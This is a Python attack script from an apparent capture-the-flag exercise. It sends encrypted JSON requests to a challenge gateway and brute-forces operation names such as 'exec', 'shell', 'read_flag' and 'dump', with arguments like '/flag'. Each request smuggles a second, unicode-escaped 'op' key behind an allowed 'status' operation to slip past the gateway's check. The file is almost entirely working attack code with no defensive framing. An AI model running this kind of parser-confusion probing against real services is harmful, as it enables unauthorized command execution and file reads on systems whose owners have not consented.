#!/usr/bin/env python3
"""Probe top candidate ops with SCALAR (string/list) args instead of dict args."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

OPS = ["read","read_file","readflag","read_flag","get_flag","flag","read_box","box","read_archive","archive",
 "exec","shell","run","cmd","operator","operator_access","access","operator_read","operator_status",
 "console","terminal","session","whoami","debug","backup","export","dump","logs","rules","file","files",
 "cat","read_file_content","read_flag_file","node_read","telemetry"]

def call_raw(g, pt_bytes):
    g.seq += 1; seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt_bytes, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, body = g.gateway_raw(env)
    return st, body

def main():
    g = gw.Gateway(); g.boot()
    vals = ["/flag", "/flag.txt", "flag", "operator", "oa"]
    hits=0; n=0
    for name in OPS:
        for v in vals:
            pt = ('{"op":"status","\\u006fp":' + json.dumps(name) + ',"args":' + json.dumps(v) + '}').encode()
            try: st, body = call_raw(g, pt)
            except Exception as e:
                print("EXC", name, v, repr(e)[:40], flush=True); time.sleep(1.2); continue
            n += 1
            if not (st == 400 and b"bad envelope" in body):
                hits += 1; print("HIT", name, repr(v), "=>", st, body[:300], flush=True)
            time.sleep(0.4)
        # list args
        for v in [["/flag"], ["operator"]]:
            pt = ('{"op":"status","\\u006fp":' + json.dumps(name) + ',"args":' + json.dumps(v) + '}').encode()
            try: st, body = call_raw(g, pt)
            except Exception as e: time.sleep(1.2); continue
            n += 1
            if not (st == 400 and b"bad envelope" in body):
                hits += 1; print("HIT-LIST", name, v, "=>", st, body[:300], flush=True)
            time.sleep(0.4)
        if n % 50 < 8: print("progress", n, "hits", hits, flush=True)
    print("DONE", n, "hits", hits, flush=True)

if __name__ == '__main__': main()
